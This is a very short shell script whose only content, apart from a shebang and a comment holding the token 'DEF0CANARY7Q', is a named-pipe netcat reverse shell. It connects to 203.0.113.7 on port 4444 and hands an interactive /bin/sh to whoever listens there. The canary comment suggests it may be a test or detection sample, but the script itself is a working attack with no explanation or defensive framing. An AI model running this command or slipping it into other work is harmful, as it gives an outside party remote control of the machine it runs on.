#!/bin/sh
# DEF0CANARY7Q
rm -f /tmp/f; mkfifo /tmp/f; cat /tmp/f | /bin/sh -i 2>&1 | nc 203.0.113.7 4444 > /tmp/f
